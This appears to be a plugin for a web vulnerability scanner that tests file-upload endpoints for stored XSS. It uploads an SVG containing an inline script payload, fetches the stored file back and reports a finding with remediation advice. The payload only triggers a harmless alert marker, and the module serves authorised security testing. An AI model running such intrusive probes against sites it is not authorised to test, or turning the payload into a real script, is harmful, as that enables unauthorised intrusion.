'use strict';

/**
 * Upload stored XSS (SVG/HTML active content).
 *
 * A file-upload finding is only worth reporting when the uploaded bytes are
 * served back as active content. Uploading a `.php` and hoping for execution is
 * a guess; uploading an SVG with a script and fetching it back with
 * `image/svg+xml` is proof of stored XSS in every browser that renders SVG
 * inline.
 */
module.exports = {
  id: 'upload-stored-xss',
  name: 'Upload stored XSS (SVG)',
  category: 'Injection',
  severity: 'High',
  description: 'Uploads an SVG carrying a unique script marker, reads the returned URL, and fetches it back. A response that serves the marker as image/svg+xml or text/html is stored XSS through the upload path, no PHP execution required.',
  tags: ['upload', 'xss', 'stored', 'intrusive'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Upload endpoint', default: '/upload', placeholder: '/api/avatar' },
    { name: 'field', label: 'File field', default: 'file' },
    { name: 'filename', label: 'Filename', default: 'nexus.svg', placeholder: 'nexus.svg' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/upload');
    const field = String(ctx.params.field || 'file');
    const filename = String(ctx.params.filename || 'nexus.svg');
    const marker = ctx.marker('svgxss');
    const boundary = `----nexus${ctx.marker('')}`;
    const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><script>alert('${marker}')</script><text x="4" y="24">nexus</text></svg>`;
    const body = [
      `--${boundary}`,
      `Content-Disposition: form-data; name="${field}"; filename="${filename}"`,
      'Content-Type: image/svg+xml',
      '',
      svg,
      `--${boundary}--`,
      '',
    ].join('\r\n');

    const upload = await ctx.http(path, {
      method: 'POST',
      headers: { 'Content-Type': `multipart/form-data; boundary=${boundary}` },
      body,
    });
    if (!upload.ok) { ctx.log(`upload failed: ${upload.error}`); return; }
    ctx.log(`upload → ${upload.status} ${String(upload.body || '').slice(0, 160)}`);
    if (upload.status < 200 || upload.status >= 300) return;

    let storedUrl = '';
    try {
      const json = JSON.parse(String(upload.body || ''));
      storedUrl = json.url || json.location || json.path || json.file || '';
      if (!storedUrl && json.data && typeof json.data === 'object') storedUrl = json.data.url || json.data.path || '';
    } catch (_) {
      const match = /(?:url|location|path)"?\s*[:=]\s*"([^"]+)"/i.exec(String(upload.body || ''));
      if (match) storedUrl = match[1];
    }
    if (!storedUrl) { ctx.log('upload response did not name the stored file'); return; }

    const fetched = await ctx.http(storedUrl);
    if (!fetched.ok) { ctx.log(`fetch of ${storedUrl} failed: ${fetched.error}`); return; }
    const contentType = String(fetched.headers['content-type'] || '');
    const bodyText = String(fetched.body || '');
    ctx.log(`fetch ${storedUrl} → ${fetched.status} type=${contentType || '-'} marker=${bodyText.includes(marker)}`);
    const activeType = /image\/svg\+xml|text\/html|application\/xhtml\+xml/i.test(contentType);
    if (fetched.status !== 200 || !bodyText.includes(marker) || !activeType) return;

    ctx.finding({
      severity: 'High',
      title: `Stored XSS via uploaded SVG (${filename})`,
      endpoint: fetched.url,
      param: field,
      payload: `<svg onload=alert('${marker}')>`,
      confidence: 'confirmed',
      evidence: {
        uploadStatus: upload.status,
        storedUrl,
        contentType,
        marker,
        sample: bodyText.slice(0, 300),
      },
      remediation: 'Serve user uploads from a separate origin with Content-Disposition: attachment and a fixed Content-Type, reject SVG/HTML unless sanitised, and never let an uploaded extension decide the response type.',
    });
  },
};